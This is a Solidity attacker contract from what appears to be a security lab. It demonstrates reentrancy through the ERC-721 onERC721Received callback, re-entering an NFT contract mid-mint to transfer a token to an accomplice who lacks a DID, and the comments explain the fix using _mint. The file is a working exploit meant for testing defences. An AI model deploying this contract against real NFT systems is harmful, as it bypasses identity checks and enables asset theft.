// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

// ATTACK LAB ONLY. NEVER DEPLOY.

/**
 * @title ReentrantHolder
 * @dev Attacker contract for the "reentrancy through the ERC-721 receive callback" demo.
 *
 *      It registers its own DID, so a Manager will issue it a token. When the token arrives
 *      through _safeMint, ERC-721 calls onERC721Received on it *before* the minting
 *      function has finished. Inside that callback this contract re-enters the NFT
 *      contract with `reentryCall` (for the original code: transferAsset to an accomplice
 *      with no DID), while the token's own record has not been written yet.
 *
 *      On the fixed contracts the token is minted with _mint, which makes no callback, so
 *      `callbacks` stays zero; tryCall then shows the later transfer attempt reverting.
 */
contract ReentrantHolder {
    address public immutable nft;
    bytes public reentryCall;
    uint256 public callbacks;
    bool public reentrySucceeded;
    bytes public reentryRevertData;

    constructor(address nft_) {
        nft = nft_;
    }

    /// @dev Any call as this contract, e.g. registerDID / registerIdentity.
    function act(address target, bytes calldata data) external returns (bytes memory) {
        (bool ok, bytes memory ret) = target.call(data);
        if (!ok) {
            assembly {
                revert(add(ret, 32), mload(ret))
            }
        }
        return ret;
    }

    /// @dev Sets the call to make from inside onERC721Received. Its first argument is
    ///      overwritten with the ID of the token being received.
    function arm(bytes calldata data) external {
        reentryCall = data;
    }

    function onERC721Received(address, address, uint256 tokenId, bytes calldata) external returns (bytes4) {
        callbacks++;
        if (msg.sender == nft && reentryCall.length > 0) {
            bytes memory data = reentryCall;
            // The first argument of the re-entry call is the token ID.
            assembly {
                mstore(add(data, 36), tokenId)
            }
            (bool ok, bytes memory ret) = nft.call(data);
            reentrySucceeded = ok;
            if (!ok) reentryRevertData = ret;
        }
        return this.onERC721Received.selector;
    }
}
